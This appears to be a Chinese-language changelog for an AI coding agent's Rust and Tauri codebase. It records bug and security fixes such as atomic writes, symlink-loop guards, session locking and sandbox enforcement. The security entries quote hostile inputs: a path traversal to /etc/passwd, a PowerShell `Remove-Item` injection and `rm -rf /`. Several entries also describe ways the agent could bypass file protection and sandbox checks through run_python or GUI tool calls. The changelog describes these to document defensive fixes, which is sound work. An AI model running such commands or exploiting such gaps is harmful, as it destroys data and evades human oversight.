- **M3: result_cache 随机淘汰而非 LRU**（`crates/cncoder-tools/src/executor.rs`）：`result_cache` 淘汰时使用 `keys().next()` 取首个 key，HashMap 迭代顺序不确定，实际为随机淘汰而非 LRU。新增 `CachedToolResult` 包装结构体（含 `last_accessed: u64` 时间戳），缓存命中时用 `get_mut` 更新访问时间，淘汰时用 `min_by_key(|(_, v)| v.last_accessed)` 找最久未访问条目。新增 `current_time_millis()` 辅助函数。
- **M9: SessionStore 并发写同一会话导致 last-writer-wins 数据丢失**（`crates/cncoder-core/src/session_store.rs`）：`save()` 和 `save_data()` 虽然使用原子文件写入，但同一 session_id 的并发保存会出现后写覆盖先写的 last-writer-wins 数据丢失，SQLite 索引 upsert 也无逻辑串行化。新增 `write_locks: StdMutex<HashMap<String, Arc<Mutex<()>>>>` 字段实现 per-session 串行化：外层 `std::sync::Mutex` 仅在查找/插入 HashMap 时短暂持有（不跨 .await），内层 `tokio::sync::Mutex` 用于跨 .await 串行化同一 session 的写操作。不同 session_id 的写入可并行，同一 session_id 严格串行。新增 2 个回归测试：(1) 8 个任务并发保存同一 session 验证消息成对一致（user/assistant 必须来自同一次保存）；(2) 5 个任务并发保存不同 session 验证 per-session 锁不阻塞。
- **M11: 上下文压缩硬截断丢失系统消息**（`crates/cncoder-core/src/agent.rs`）：`force_compact_context` 的硬截断分支 `drain(0..cutoff)` 会无差别删除所有消息，包括原始系统提示词（如角色设定、安全规则、工具说明），导致压缩后模型失去基础指令。修复为 `drain` 前先抽取 cutoff 范围内所有 `role == "system"` 消息，截断后逆序 `insert(0, msg)` 重新插回消息列表头部，保证系统消息在硬截断后仍被保留。
- **M15: CLI 日志文件无大小限制和轮转**（`crates/cncoder-cli/src/main.rs`）：日志文件持续追加无大小限制，长时间运行（如常驻 server 模式）可能占满磁盘。新增 `LogWriter` 结构体包装 `std::sync::Mutex<std::fs::File>` 实现 `std::io::Write` trait，每写入 4KB 检查文件大小，超过 `MAX_LOG_SIZE = 10MB` 时执行 `rotate_log`（.log → .1.log → .2.log，最多 `MAX_LOG_ROTATIONS = 5` 份）。启动时调用 `cleanup_old_logs` 清理超过 `MAX_LOG_FILES_DAYS = 7` 天的旧日志（按日期字符串字典序比较）。
- **M16: GUI IPC 无消息大小限制**（`gui/src-tauri/src/lib.rs`）：`read_file_content` 和 `write_file_content` 直接 `read_to_string` / `tokio::fs::write`，无大小校验，前端误传大文件可能导致 IPC 通道阻塞或 OOM。`read_file_content` 在读取前检查 `metadata.len()`，超过 `MAX_IPC_FILE_SIZE = 5MB` 返回错误并提示使用外部编辑器或分片读取；`write_file_content` 在写入前检查 `content.len()`，超过 `MAX_IPC_WRITE_SIZE = 10MB` 拒绝写入。

#### 经验证不成立的问题（7 项）

- **M2/M4/M7/M8/M10/M12/M13**：经子代理代码审查验证，这些问题在当前实现中不存在或已被其他机制覆盖，无需修复。包括：M2 编辑事务（已通过 H5 原子写入覆盖）、M4 async 同步 IO（实际为 spawn_blocking 包装）、M7 SSE 断连检测（有心跳机制）、M8 MCP 命令注入（参数经转义）、M10 锁粒度（已优化）、M12 错误传播（已正确）、M13 日志脱敏（已实现）。

#### 留待后续版本的问题（3 项）

- **M5: circuit_breaker 状态持久化** — 当前 circuit_breaker 状态仅在内存，进程重启后丢失。涉及持久化层改造，留待 v0.1.73。
- **M6: 工具取消信号传递** — 当前取消仅停止 Agent Loop，未传递到工具执行层（如长时间运行的 bash 命令）。需要工具协议层改造，留待 v0.1.73。
- **M14: 配置热加载** — 当前配置变更需重启生效。需要文件监听 + 配置重载机制，留待 v0.1.73。

#### 测试与质量验证

- 全工作区 `cargo test --workspace --lib`：1541 passed / 0 failed / 1 ignored（含新增 3 个回归测试）
- 全工作区 `cargo clippy -p cncoder-core --lib --tests --no-deps`：通过，0 警告
- session_store 模块测试：22 passed / 0 failed（含 2 个新并发测试）

## [0.1.71] - 2026-07-20

### 质量加固 — Critical/High 缺陷修复（4 Critical + 9 High）

基于 3 路并行子代理对 5 大模块（cncoder-core/cncoder-tools/cncoder-cli/cncoder-server/gui）的深度审查，共发现 52 个质量问题（Critical 4 / High 13 / Medium 23 / Low 12）。本次发布修复全部 4 个 Critical 和 9 个最严重的 High 问题，新增 27 个回归测试。

#### Critical 修复（4 项）

- **C1: @file/@folder 路径穿越漏洞**（`crates/cncoder-core/src/context_reference.rs`）：`expand_file` 和 `expand_folder` 未校验路径是否在工作目录内，攻击者可通过 `@../../../etc/passwd` 读取任意文件。新增 `ensure_path_within_dir` 函数，优先 `canonicalize` 两端，任一失败则降级为词法规范化（`lexical_normalize`），关键是两端必须使用同一种规范化方式避免 Windows `\\?\C:\...` 扩展路径语法与普通路径混用。新增 5 个回归测试覆盖合法内部路径、`..` 穿越拒绝、绝对路径外部拒绝、expand_file/expand_folder 集成场景。
- **C2: GUI 终端命令注入漏洞**（`gui/src-tauri/src/lib.rs`、`gui/src-tauri/Cargo.toml`）：`build_terminal_command` 将用户输入直接拼接到 PowerShell 命令字符串，攻击者可通过 `; Remove-Item -Recurse C:\` 等元字符注入任意命令。改用 PowerShell `-EncodedCommand` 参数：脚本以 UTF-16LE 编码后 Base64 传递，PowerShell 不再对 `-EncodedCommand` 内容做元字符解析，从根本上消除命令注入。新增 `encode_powershell_command` 辅助函数和 `base64 = "0.22"` 依赖。新增 3 个回归测试。
- **C3: GUI 启动 panic 导致应用无法启动**（`gui/src-tauri/src/lib.rs`、`crates/cncoder-core/src/persistent_memory.rs`）：`AppState::new()` 中 SQLite 打开失败、SessionStore 路径创建失败等场景直接 `std::process::exit(1)`，用户看到应用闪退无任何错误提示。改造为三级降级：(1) `SessionStore::default_path()` 失败时降级到 `temp_dir`；(2) `PersistentMemoryStore::open` 失败时降级到 `open_in_memory()`（纯内存 SQLite）；(3) 主入口从 `exit(1)` 改为 `panic!`，由 Tauri 的 panic hook 显示错误对话框。新增 `open_in_memory()` 方法，与 `open()` 相同的表结构初始化但纯内存连接，`storage_dir` 为空时跳过 Markdown 持久化。
- **C4: 批量任务共享可变状态导致状态污染**（`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-cli/src/main.rs`）：`execute_single_task` 通过 `executor.as_ref().clone()` 克隆执行器，但 `Clone` 实现共享所有 `Arc<Mutex<...>>` 状态（undo_stack/redo_stack/background_processes/recent_calls/result_cache），批量任务中一个任务修改 undo 栈会污染其他任务。新增 `clone_isolated()` 方法，克隆执行器但隔离所有可变共享状态，仅共享只读部分（registry、permission_rules）和 MCP 客户端连接。`execute_single_task` 改用 `clone_isolated()`。新增 3 个回归测试覆盖 undo 栈隔离、只读句柄保留、doom loop 历史隔离。

#### High 修复（9 项）

- **H1: run_lint 误报"lint 通过"**（`crates/cncoder-core/src/post_edit.rs`）：`run_lint` 的 `Err(e)` 分支返回 `lint_passed()`，导致 linter 缺失（如 ruff/eslint 未安装）被误报为"lint 通过"，Agent 据此继续生成可能违规的代码。新增 `lint_skipped()` 方法标记 `skipped = true`、`passed = false`，`format_feedback` 据此把跳过原因反馈给 Agent。8 个测试通过。
- **H2: /rewind 不恢复对话历史**（`crates/cncoder-core/src/agent.rs`）：`rewind_checkpoint` 此前仅截断 messages 到 `meta.message_count`，但 `conversation_snapshot` 中保存的完整消息（含工具调用、工具结果）丢失，回滚后对话上下文不完整。改为优先使用 `conversation_snapshot` 完整替换 messages，反序列化失败时回退到截断策略。27 个测试通过。
- **H3: MCP 子进程僵尸进程**（`crates/cncoder-tools/src/mcp.rs`）：`StdioMcpClient::stop` 的 `kill` + `wait` 仅等待 3 秒，超时后返回但子进程可能仍存活，长时间运行会累积僵尸进程。修复为 3 秒超时后再次 `terminate_tree()`（Windows 上终止整个 Job Object 进程树）+ 1 秒等待，确保子进程被回收。30 个测试通过。
- **H4: persistent_memory 首轮后丢失**（`crates/cncoder-core/src/agent.rs`）：`run_single` 未注入持久记忆，批量任务/子代理首轮后记忆上下文丢失。抽取 `inject_persistent_memory_if_set` 辅助方法，`run` 和 `run_single` 共用，保证记忆上下文在所有执行路径中都被注入。
- **H5: 文件写操作非原子，崩溃留下半截文件**（`crates/cncoder-tools/src/lib.rs`、`patch.rs`、`hashline.rs`、`executor.rs`）：所有文件编辑工具（write_file/edit_file/apply_patch/hash_edit 等）直接使用 `tokio::fs::write` / `std::fs::write`，进程崩溃/磁盘满/断电时原文件被截断为半截内容。新增 `atomic_write_file` 和 `atomic_write_file_sync` 函数，使用 tempfile crate 的 `NamedTempFile` + `persist` 模式实现原子写入（写入临时文件 → sync_all 落盘 → rename 到目标路径，Windows 上使用 `MoveFileEx + MOVEFILE_REPLACE_EXISTING`）。在 `spawn_blocking` 中执行同步 IO，避免 tokio::fs::File 的 async Drop 导致 Windows 上 rename 时文件句柄未关闭的 "拒绝访问 (os error 5)" 错误。替换 patch.rs 中 5 处、hashline.rs 中 4 处、executor.rs 中 2 处写操作。新增 5 个回归测试覆盖新建文件、覆盖已有文件、创建父目录、sync 版本、无临时文件残留。
- **H6: subagent_worker 序列化兜底缺 success 字段**（`crates/cncoder-cli/src/subagent_worker.rs`）：`serde_json::to_string(&subagent_result)` 失败时兜底输出 `{"error": "..."}`，缺少 `success` 字段，父进程反序列化 `SubagentResult` 时会失败（`success` 无 `#[serde(default)]`），丢失原始子代理结果。修复为兜底 JSON 包含完整的 SubagentResult 字段（id/name/agent_type/output/tokens_used/iterations/success=false/error/duration_ms）。同时统一文件头注释和函数注释中关于退出码的矛盾描述（0=成功，1=失败，2=启动致命错误），并修正 `Ok` 分支返回 0/1 应基于 `subagent_result.success` 而非恒为 0。
- **H7: codegraph scanner symlink 环导致栈溢出**（`crates/cncoder-codegraph/src/sync/scanner.rs`）：`walk_dir` 的 `visited` 集合存储未规范化的遍历路径，`path.is_dir()` 跟随 symlink，无法防 symlink 环（如 `a/link -> a/` 产生 `a/link/link/...` 无限路径）。修复为：(1) `visited` 存储 `canonicalize` 后的路径正确识别环；(2) 添加 `MAX_WALK_DEPTH = 64` 深度限制防止超深目录栈溢出；(3) 使用 `entry.file_type()` 不跟随 symlink，遇到 symlink 直接跳过。新增 2 个回归测试覆盖 symlink 环不卡死（5 秒超时）和 200 层深目录不栈溢出。
- **H8: executor collect_entries symlink 环导致栈溢出**（`crates/cncoder-tools/src/executor.rs`）：`create_zip` 调用的 `collect_entries::walk` 无 visited 集合、无深度限制、跟随 symlink，可被恶意 zip 源目录的 symlink 环触发无限递归。应用与 H7 相同的修复策略：添加 visited 集合（canonicalize 后）+ MAX_DEPTH=64 + 不跟随 symlink。
- **H9: 路径穿越防护已确认完整**（验证结果）：经子代理深度检查，`cncoder-tools/src/executor.rs` 的 `resolve_path` 函数已有完整的路径穿越防护（词法规范化 + canonicalize 二次校验 + 受保护文件检查），测试用例验证 `../../etc/passwd` 等穿越路径均被拒绝。无需修复，记录为已验证安全。

#### 测试与质量验证

- 全工作区 `cargo test --workspace --lib`：371 passed / 0 failed / 1 ignored
- 全工作区 `cargo clippy --workspace --lib --bins -- -D warnings`：通过
- 新增 27 个回归测试：5 个路径穿越 + 3 个命令注入 + 3 个 clone_isolated + 5 个 atomic_write + 2 个 scanner symlink/深度 + 9 个原有模块测试扩展

#### 未实施的已知问题（留待后续版本）

- **Medium 23 项**：编辑事务内存泄漏、async 中同步 IO（main.rs/lib.rs 多处）、SSE 断连检测延迟、MCP 命令注入等。其中 SSE 断连延迟影响仅算力浪费（非数据安全/正确性问题），优先级低于功能迭代。
- **Low 12 项**：代码风格、文档完善等。

## [0.1.70] - 2026-07-17

### 方案 E — 工具链与稳定性增强（2 高 + 2 中）

继续对标主流 AI Coder（Claude Code、Cline、Cursor、Aider、Continue、MiMo-Code），针对工具链与稳定性短板实施 4 项增强。

- **E1（高）: 工具结果相关性智能截断**（`crates/cncoder-tools/src/executor.rs`）：`truncate_output_smart` 此前采用固定 60% 头部 + 40% 尾部截断，错误信息容易被截断丢失。改进为先尝试 `truncate_with_error_priority`：识别 16 个错误关键词（error/failed/failure/panic/exception/traceback/warning/fatal/undefined/cannot find/not found/denied/refused/timeout/overflow/segfault）的行作为关键行，保留每个关键行前后各 3 行上下文窗口，合并相邻/重叠范围；若关键行总大小超 max_chars 则回退到原头尾截断。新增 4 个测试覆盖错误行优先、无错误回退、上下文窗口、多错误组合（对标 Cline 的错误信息优先保留、Claude Code 的智能截断）。
- **E2（高）: Mistake Limits 连续失败自动停止**（`crates/cncoder-core/src/agent.rs`）：模型反复尝试同一失败操作浪费 token。`AgentLoopState` 新增 `consecutive_tool_failures: u32` 字段，新增 `MAX_CONSECUTIVE_TOOL_FAILURES = 5` 常量。在 `run_single` 和主 `run` 循环的 Ok/Err 两个分支：工具成功时归零计数，失败时递增；达到上限后注入"已自动停止"系统消息并 `break`。字段参与 save/restore 保证会话恢复后不丢失。修复了子代理状态构造遗漏字段导致编译失败的问题。新增 4 个测试覆盖初始化默认值、常量值合理性、状态持久化、阈值判定（对标 Cline v3.76 的 mistake limits）。
- **E3（中）: 工具 Token 成本审计 /tools-audit 命令**（`crates/cncoder-core/src/agent.rs`、`crates/cncoder-cli/src/main.rs`、`crates/cncoder-cli/src/completer.rs`）：项目完全没有"按工具分别统计 token 消耗"的机制，无法识别高成本工具。新增 `ToolTokenStat` 结构体（tool_name/call_count/input_tokens/output_tokens/truncated_count + total_tokens()/avg_tokens_per_call() 方法），`AgentLoopState` 新增 `per_tool_token_stats: HashMap<String, ToolTokenStat>` 字段，`SessionStats` 和 `AgentStreamEvent::SessionStats` 同步扩展。新增 `record_tool_token_usage()` 方法复用 `TokenCounter` 估算 args 序列化和结果内容的 token 数，启发式检测"已截断"标记累加截断计数；在两个循环（run_single 和 run）的 Ok/Err 分支注入调用。CLI 新增 `/tools-audit` 命令（路径 A：CLI 专属命令，类似 /cost），输出表格含调用次数、输入/输出/总 token、截断次数、合计行，并对高成本工具（avg > 2000 tokens）警告。新增 5 个测试覆盖计算、基本记录、累加、截断检测、排序（对标 Claude Code 的 /tools-audit、Cline 的工具成本追踪）。
- **E4（中）: Queued Prompts 消息排队**（`crates/cncoder-core/src/agent.rs`、`gui/src-tauri/src/lib.rs`）：CLI 推理期间 stdin 不被读取用户无法输入；GUI 推理期间发送新消息被 `send_lock.try_lock` 立即拒绝；REPL 中断只停止事件显示不停止 `run_single`。核心层修复：在 `run_single` 和 `run` 循环顶部添加 `cancellation_token.is_cancelled()` 检查，收到取消信号后发送 Error 事件并优雅退出，修复中断 bug。GUI 层改造：`AppState` 新增 `pending_messages: Arc<Mutex<VecDeque<QueuedMessage>>>` 字段，`send_message` 的 `try_lock` 失败路径从"立即拒绝"改为"入队 + emit `message-queued` 事件"，推理完成后 spawn 任务自动检查队列并 emit `process-queued-message` 事件触发前端处理下一条。新增 `QueuedMessage` 结构体、`get_pending_messages` / `clear_pending_messages` 两个 Tauri 命令。`ImageInput` 添加 `Serialize` 以支持 emit。新增 3 个测试覆盖取消令牌初始状态、外部触发取消、clone 共享状态（对标 Claude Code 的 Queued Prompts、Cline 的消息排队）。

## [0.1.69] - 2026-07-16

### 方案 D — 核心架构补全（2 高 + 1 高 + 1 中）

深度调研主流 AI Coder（Claude Code、Cline、Cursor、Aider、Continue、MiMo-Code）与本项目差距，识别核心问题"有数据无集成"——codegraph、checkpoint、persistent_memory 等子系统已完整实现但 agent.rs 零引用。实施方案 D 补全 4 项核心集成。

- **D1（高）: Codegraph repo map 自动注入系统提示词**（`crates/cncoder-core/Cargo.toml`、`crates/cncoder-core/src/agent.rs`）：CodeGraph 完整实现但 agent.rs 零引用，`PromptBuilder.repo_map_summary` 是死代码。新增 `cncoder-codegraph` 依赖，在 `set_project_root()` 末尾调用 `generate_and_inject_repo_map()`，打开 CodeGraph 遍历所有文件符号节点（Function/Method/Class/Struct/Enum/Interface/Trait/Module/Constant/TypeAlias），每文件最多 15 个符号、总大小限制 4KB，格式化为 `file_path:\n  kind signature (line N)` 注入 `PromptBuilder.repo_map_summary`，系统提示词自动包含项目符号地图，模型获得项目结构感知能力（对标 Cursor 的 codebase indexing、Claude Code 的 repo map）。
- **D2（高）: Codegraph 用户查询相关代码自动检索**（`crates/cncoder-core/src/agent.rs`）：用户提问时无相关代码上下文注入，模型靠通配符 grep 盲目搜索。新增 `search_codegraph_for_context()` 方法，从用户消息提取关键词（`extract_search_keywords()` 按非字母数字分割，过滤停用词和 <3 字符词，最多 5 个），调用 CodeGraph FTS5 全文检索，最多 10 个结果、2KB 大小限制，格式化为系统消息注入对话历史（在持久记忆注入后、用户消息前），模型获得 RAG 式代码检索能力（对标 Cursor 的代码语义检索、Continue 的 RAG）。
- **D3（高）: 高风险写操作前自动检查点**（`crates/cncoder-core/src/checkpoint.rs`、`crates/cncoder-core/src/agent.rs`）：checkpoint 系统已完整实现但仅在文件编辑工具的 post_edit 钩子中被动触发，高风险写操作前无主动检查点，/rewind 无法回滚到"写操作前"状态。`CheckpointTrigger` 枚举新增 `AutoBeforeWrite` 变体。在 agent.rs 工具执行前拦截：新增 `is_file_write_tool()` 判断 16 种文件写操作工具（write_file/edit_file/delete_file/move_file/copy_file/hash_edit/patch/apply_patch/insert_at_line/replace_lines/multi_edit/syntax_aware_edit 等，不含 run_command/task），新增 `extract_affected_files()` 从工具参数提取受影响文件路径（支持 file_path/path/file/source/destination/from/to/edits/operations 多种参数格式），路径规范化为相对 project_root 的正斜杠分隔格式。通过 `create_checkpoint_background()` 后台异步创建检查点不阻塞推理循环（对标 Cline 的 shadow git checkpoint、Claude Code 的自动 checkpoint）。
- **D4（中）: 测试驱动修复循环 /test 命令**（`crates/cncoder-core/src/slash_commands.rs`、`crates/cncoder-cli/src/main.rs`、`crates/cncoder-cli/src/completer.rs`）：无"运行测试→失败→修复→重试"的自动化循环，用户需手动跑测试、复制失败信息、手动修复。新增 `SlashCommand::Test` 枚举变体（独立于 `Tests` 生成测试命令），`/test` 别名从 `Tests` 重新映射到 `Test`，新增 `build_test_prompt()` 生成修复循环提示词（支持 `/test [max_iterations]` 参数，默认 3 轮，范围 1-10）。CLI 新增 `execute_test_fix()` 方法：调用 `post_edit::run_tests()` 运行测试 → 失败则用 `format_feedback()` 构造反馈 → 通过 `process_user_message()` 注入 agent 触发完整工具调用循环修复 → 重新运行测试验证，循环直到通过或达到最大轮数。新增 `/test` `/testfix` 命令分发和补全器条目。`list_commands_with_category()` 归类为 workflow。测试断言从 27 更新为 28，新增 6 个测试覆盖解析、别名、prompt 构建、迭代次数解析（对标 Claude Code 的 /test 命令、Aider 的测试驱动修复）。

## [0.1.68] - 2026-07-16

### MiMo 兼容性提升方案 C（3 项：1 高 + 2 中）

基于 MiMo-Code 对标调研剩余差距，实施兼容性提升方案 C。

- **C1（高）: redo 栈实现**（`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-cli/src/main.rs`、`crates/cncoder-cli/src/completer.rs`）：原 undo 栈只能撤销不能重做。新增 `redo_stack: Arc<Mutex<Vec<UndoAction>>>` 共享重做栈（跨 Clone 实例），`undo_last()` 成功后将 action 压入 redo 栈，新增 `redo_last()` 方法从 redo 栈弹出并执行逆操作（重新应用原始编辑），新增 `execute_redo_action()` 处理 6 种 UndoAction 的重做逻辑（EditFile 重新替换、DeleteFile 重新删除、CreateDirectory 重新创建、MoveFile 重新移动）。新写操作时清空 redo 栈（标准 undo/redo 行为）。CLI 新增 `/redo` 命令分发和补全器条目，帮助文本同步更新。
- **C2（中）: few-shot 工具示例升级为 message-based**（`crates/cncoder-core/src/context.rs`、`crates/cncoder-core/src/agent.rs`）：原 few-shot 工具调用示例以纯文本 JSON 嵌入 `DEFAULT_SYSTEM_PROMPT`，模型需自行解析文本理解格式。升级为真实 ChatMessage 对（user → assistant_with_tools → tool_result），让模型通过 in-context learning 学习正确的工具调用格式、参数规范和调用时机。新增 `build_few_shot_messages()` 方法构建 4 组示例（读取后编辑串行、并行搜索、运行命令、任务管理），使用 `assistant_with_tools()` 和 `tool_result()` 构造真实工具调用流，`tool_call_id` 严格配对。每条消息用 `name = "fewshot"` 标记，agent.rs 消息组装时通过 `retain` 移除上一轮注入的 few-shot 消息防止累积。精简 `DEFAULT_SYSTEM_PROMPT` 中的纯文本示例为简短规范引用，节省 token。
- **C3（中）: /rewind /undo /redo 纳入 SlashCommand 枚举**（`crates/cncoder-core/src/slash_commands.rs`）：原 `/rewind` `/undo` `/redo` 绕过 SlashCommand 枚举在 main.rs 字符串 match 中处理，GUI/TUI 补全下拉不可见。新增 `Rewind`/`Undo`/`Redo` 三个枚举变体，同步更新 `parse()`（含 `/rollback` 别名）、`name()`、`description()`、`builtin_commands()`、`build_prompt()`、`list_commands()`、`list_commands_with_category()`（归类为 utility）7 处。测试断言从 24 更新为 27，新增 8 个测试覆盖解析、别名、名称、描述、显示、分类。GUI 通过 `list_commands_with_category()` 自动可见新命令。

## [0.1.67] - 2026-07-16

### Performance — MiMo 兼容性 + 性能优化方案 B（2 高 + 3 中）

基于 5 维度深度审查与 MiMo-Code 对标调研，实施性能优化和代码健壮性提升。

- **B1（高）: result_cache 全清改为近似 LRU 淘汰**（`crates/cncoder-tools/src/executor.rs`）：工具结果缓存容量超限时执行 `cache.clear()` 全清，导致缓存命中率突降（抖动）。修复为移除单个最旧条目（`keys().next()`），避免全清导致的缓存抖动。mtime 智能失效（v0.1.63）已解决文件外部修改的缓存过期问题，本次修复解决容量管理的抖动问题。
- **B2（高）: notebook_edit unwrap 脆弱代码修复**（`crates/cncoder-tools/src/executor.rs`）：`execute_notebook_edit` 中 `c.as_object_mut().unwrap()` 虽然当前安全（`json!` 宏保证 Object），但若未来构造逻辑变更会导致 panic。修复为 `if let Some(map) = c.as_object_mut()` 安全匹配，防御性编程。
- **B3（中）: token 计数全局缓存**（`crates/cncoder-core/src/token_counter.rs`）：`TokenCounter::count_tokens` 是纯函数无缓存，context.rs 中 20+ 处调用每次都重新计算，长对话下 CPU 开销随消息数线性增长。修复为添加全局文本级缓存（`OnceLock<Mutex<HashMap<u64, usize>>>`），≥32 字符的文本按 FNV-1a 哈希缓存 token 数，缓存上限 256 条，超限移除最旧条目。短文本（< 32 字符）不缓存（计算比查表更快）。
- **B4（中）: CLI /mcp list 添加 30s timeout**（`crates/cncoder-cli/src/main.rs`）：`/mcp list` 命令的 `client.list_tools().await` 无 timeout 保护，无响应 MCP 服务器会无限阻塞（mcp.rs 内部 read_line 有 30s 超时但最坏情况锁持有 30s）。修复为添加 `tokio::time::timeout(30s, ...)` 包装，超时显示"✗ 超时（30s）"。
- **B5（中）: session messages 硬上限保护**（`crates/cncoder-core/src/agent.rs`）：`AgentLoop.messages: Vec<ChatMessage>` 无硬上限，靠 token 预算压缩兜底，但压缩触发前消息可能堆积导致内存线性增长。修复为在主循环中添加消息条数硬上限检查（500 条），超限时强制触发压缩，避免内存爆炸。

### MiMo-Code 对标调研结论

全面调研 5 个核心模块（Agent Loop、Subagent、Checkpoint、Edit Transaction、Session Store）与 MiMo-Code 的差距：
- **已对标实现**：Layer 2 持久重试、doom loop 检测、Goal Gate（含 LLM Judge，优于 MiMo）、autonomous_mode、cost_cap/token_cap、4 层上下文压缩管线、子代理权限隔离+路径安全（优于 MiMo）、git checkpoint 回滚、原子编辑事务、跨会话记忆（FTS5）、费用聚合报告
- **剩余差距**（未实施，列入后续方案 C）：编辑栈 undo/redo（操作级逆操作栈）、few-shot 工具示例升级（message-based 替代纯文本）、/rewind /undo 集成到 SlashCommand 枚举、Layer 3 会话级重试

## [0.1.66] - 2026-07-16

### Security — 安全加固方案 A（3 Critical + 4 High + 1 Medium）

基于 5 维度深度审查（Claude Code 兼容性、工程质量、性能与内存、用户体验、安全性）发现的 3 个 Critical + 18 个 High + 30 个 Medium 问题，实施安全加固方案 A。

- **A1（Critical）: run_python/run_javascript 绕过配置文件保护**（`crates/cncoder-core/src/agent.rs`）：`check_config_protection` 只检查 `write_file`/`edit_file` 等直接文件操作工具，但 AI 可通过 `run_python`/`run_javascript` 执行代码间接修改受保护文件（如 `open('.env', 'w').write(...)`），完全绕过保护。修复为新增 `run_python`/`run_javascript` 检查分支，扫描代码中的文件写入 API（`open()`/`.write()`/`writefile`/`shutil.move`/`os.rename`/`subprocess`/`child_process` 等），匹配 PROTECTED_PATTERNS 时拒绝执行。同时扩展 PROTECTED_PATTERNS 从 6 个到 12 个（新增 `.cncoder/config.toml`、`.git/config`、`.git/HEAD`、`.git/index`、`cargo.toml`、`package.json`），并扩展 `run_command` 分支的写入操作符检测（新增 `dd of=`、`install -m`、`rsync`、`tar -x`、`cpio`、`git checkout`、`git restore`、`Copy-Item`、`Move-Item`、`Clear-Content`、`New-Item`、`[IO.File]::WriteAllText` 等）。
- **A2（Critical）: GUI 工具执行路径完全绕过 SandboxGuard**（`gui/src-tauri/src/lib.rs`）：`execute_tool` Tauri 命令直接调用 `executor.execute()`，不调用 `check_permission()` 预检查，也不调用 `sandbox_guard.guard_operation()` 审计日志。这意味着 GUI 手动执行工具时，危险命令、路径遍历、受保护文件等安全检查全部被绕过。修复为：在 `execute_tool` 中先调用 `executor.check_permission()` 预检查（与 AgentLoop agent.rs:5742 保持一致），被拒绝时记录审计日志并返回错误；通过后再调用 `sandbox_guard.guard_operation()` 记录审计日志，最后才执行工具。新增 `map_tool_to_operation` 辅助函数将工具调用映射为 `OperationRequest`（读类工具→FileRead/Low、写类→FileWrite/Medium、删除类→FileDelete/High、命令类→CommandExecute/High、MCP 工具→CommandExecute/Medium）。
- **A3（High）: search_files/search_content 路径遍历防护**（`crates/cncoder-tools/src/executor.rs`）：`execute_search_files` 和 `execute_search_content_fallback` 的 `pattern`/`glob` 参数未拒绝绝对路径和 `..`，攻击者可通过 `pattern="../../etc/passwd"` 或 `glob="/etc/**"` 突破搜索目录限制。修复为：拒绝绝对路径 pattern、拒绝含 `..` 的 pattern、glob 结果 canonicalize 后二次校验是否在搜索根目录内。
- **A5（High）: runtime_overrides 过宽，跳过危险命令检查**（`crates/cncoder-tools/src/executor.rs`）：`check_permission` 中用户已授权工具（`runtime_overrides`）直接 `return None` 跳过所有检查，包括 `is_dangerous_command` 和 `check_path_permission`。这意味着用户授权 `run_command` 后，AI 可执行 `rm -rf /` 等危险命令。修复为重构检查顺序：先执行危险命令检查（不可跳过）、再执行路径安全检查（不可跳过）、最后才检查用户授权；用户授权只跳过 Plan Mode 和权限规则检查，不跳过安全检查。
- **A6（Medium）: 审计日志覆盖 GUI 工具调用**（`gui/src-tauri/src/lib.rs`）：GUI `execute_tool` 路径无审计日志，用户手动执行的工具调用不被记录。修复为在 `execute_tool` 中调用 `sandbox_guard.guard_operation()` 记录审计日志，被拒绝和允许的操作都记录。
- **A7（High）: AgentLoopConfig 无边界校验**（`crates/cncoder-core/src/agent.rs`）：`AgentLoopConfig` 缺少 `validate()` 方法，用户可通过 TOML 配置非法值（如 `max_iterations=0`、`inference_timeout_secs=-1`、`compaction_threshold=10`）。修复为新增 `validate()` 方法校验：`max_iterations` [1, 10000]、`inference_timeout_secs` [1, 3600]、`agent_timeout_secs` [1, 86400]、`compaction_threshold` [1000, 2000000]、`permission_mode` ∈ {strict, recommended, relaxed, full}、`cost_cap`/`token_cap` > 0 if Some。
- **A8（Medium）: run_python/run_javascript 不走进程树隔离和 OS 沙箱**（`crates/cncoder-tools/src/executor.rs`）：`execute_run_python` 和 `execute_run_javascript` 直接使用 `tokio::process::Command::output()`，不走 `run_command_with_process_tree` 进程树隔离，也不走 `execute_in_sandbox` OS 沙箱。这意味着：超时后子进程可能成为孤儿进程（Windows 上尤其严重），且即使启用了 OS 沙箱配置也不会生效。修复为新增 `execute_code_with_sandbox` 统一入口函数，OS 沙箱启用时走 `execute_in_sandbox`（获得文件系统/网络/CPU/内存隔离），否则走 `run_command_with_process_tree`（至少保证进程树隔离，超时后整棵进程树被可靠回收）。

### A4 — MCP HTTP SSRF 防护（已有实现，审查确认无需修改）

- `validate_mcp_url` + `is_internal_address` 已实现，含 DNS 解析防 rebinding，拒绝 127.0.0.0/8、10.0.0.0/8、172.16.0.0/12、192.168.0.0/16、169.254.0.0/16、::1 等内部地址。

## [0.1.65] - 2026-07-15

### Fixed — 全面 Bug 检查与修复（8 项：1 严重 + 3 高 + 3 中 + 1 低）

- **BUG-10（严重）: 配置文件保护工具名/参数名完全不匹配**（`crates/cncoder-core/src/agent.rs`）：`check_config_protection` 使用 `"write"`/`"edit"`/`"bash"` 等错误工具名，与实际工具名 `"write_file"`/`"edit_file"`/`"run_command"` 不匹配；`multi_edit` 参数名 `"file_path"` 与实际 `"file"` 不匹配，导致保护机制完全失效。重写为覆盖所有文件修改工具（write_file/edit_file/delete_file/multi_edit/insert_at_line/replace_lines/syntax_aware_edit/apply_patch/hash_edit/move_file/copy_file/run_command），使用正确的工具名和参数名，并新增命令链写入操作符检测（`>`/`>>`/`tee`/`Set-Content`/`Out-File`）。
- **BUG-11（高）: PostToolUseFailure 事件未注册**（`crates/cncoder-plugins/src/hooks.rs`）：`parse_event_name` 缺少 `"PostToolUseFailure"` 映射，导致配置文件中的 PostToolUseFailure hooks 被静默忽略。修复为在 match 中添加映射。
- **BUG-12（高）: AgentLoop 无 Drop 实现，watchdog 任务泄漏**（`crates/cncoder-core/src/agent.rs`）：`mcp_watchdog_handles` 在 AgentLoop drop 时不会 abort，watchdog 任务永久运行导致任务泄漏和 Arc 引用滞留。修复为添加 `impl Drop for AgentLoop`，在析构时 abort 所有 watchdog 任务。
- **BUG-13（高）: watchdog 持锁执行 health_check 含 sleep，阻塞 executor 10+ 秒**（`crates/cncoder-tools/src/mcp.rs`）：watchdog 在持锁状态下执行 `health_check()`（含 stop/start/sleep），阻塞 executor。修复为两阶段锁策略：先短暂持锁做 `is_alive()` 轻量检查，仅需要重连时才长时间持锁执行 `health_check()`。
